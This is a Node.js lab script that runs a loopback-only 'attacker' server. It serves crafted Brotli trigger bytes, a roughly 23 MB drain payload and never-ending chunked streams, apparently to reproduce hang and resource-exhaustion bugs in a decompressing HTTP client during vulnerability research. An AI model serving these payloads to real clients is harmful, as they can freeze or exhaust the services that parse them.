// phase37a isolated lab: loopback-only "attacker" Brotli response server.
// Binds 127.0.0.1 only. Serves the three public trigger shapes + two functional controls.
'use strict';
const http = require('http');
const zlib = require('zlib');

const PORT = parseInt(process.env.ATTACKER_PORT || '18431', 10);
const hex = (s) => Buffer.from(s.replace(/\s+/g, ''), 'hex');

// Public trigger shapes recorded in phase31/REPORT_p31.md section 2.2
const T8 = hex('4200800801002082');                                   // 8-byte NEEDS_MORE_INPUT spin (state=20)
const T13 = hex('90004004010040040501014000');                        // 13-byte DecodeCommandBlockSwitch trigger
const PREFIX = '8b000046a440861f6aaf2f0409414a104902a57a74f8fdaf473dea518f7ad4a31e';
const UNIT = 'f5a8473dea518f7ad4a31e';
const SUFFIX = '528fe207';

function drain23m() {
  const n = 2097151;
  const pre = hex(PREFIX), unit = hex(UNIT), suf = hex(SUFFIX);
  const buf = Buffer.alloc(pre.length + unit.length * n + suf.length + 65 + 1);
  let off = 0;
  pre.copy(buf, off); off += pre.length;
  for (let i = 0; i < n; i++) { unit.copy(buf, off); off += unit.length; }
  suf.copy(buf, off); off += suf.length;
  buf.fill(0x20, off, off + 65); off += 65;
  buf[off] = 0x03;
  return buf;
}

const PLAIN = Buffer.from('{"hello":"node-fetch-br-control","n":12345}\n'.repeat(64));

const ROUTES = {
  '/valid': () => zlib.brotliCompressSync(PLAIN),
  '/fake-br': () => PLAIN,
  '/trigger8': () => T8,
  '/trigger13': () => T13,
  '/drain23m': () => drain23m(),
};

const server = http.createServer((req, res) => {
  const path = (req.url || '/').split('?')[0];
  const fn = ROUTES[path];
  const rec = { path, ua: req.headers['user-agent'] || null, ae: req.headers['accept-encoding'] || null, te: req.headers['transfer-encoding'] || null, cl: req.headers['content-length'] || null };
  process.stdout.write('REQ ' + JSON.stringify(rec) + '\n');
  if (path === '/trigger8-hold' || path === '/trigger13-hold') {
    // send the trigger bytes chunked and keep the connection open: the stream never ends.
    const body = path === '/trigger8-hold' ? T8 : T13;
    res.writeHead(200, { 'Content-Type': 'application/json', 'Content-Encoding': 'br', 'Transfer-Encoding': 'chunked' });
    res.write(body);
    const t = setTimeout(() => { try { res.end(); } catch (e) { /* ignore */ } }, 60000);
    req.on('close', () => clearTimeout(t));
    return;
  }
  if (!fn) { res.writeHead(404); res.end('nope'); return; }
  const body = fn();
  res.writeHead(200, {
    'Content-Type': 'application/json',
    'Content-Encoding': 'br',
    'Content-Length': String(body.length),
    'Connection': 'close',
  });
  res.end(body);
});

server.listen(PORT, '127.0.0.1', () => {
  process.stdout.write('ATTACKER_READY ' + PORT + '\n');
});
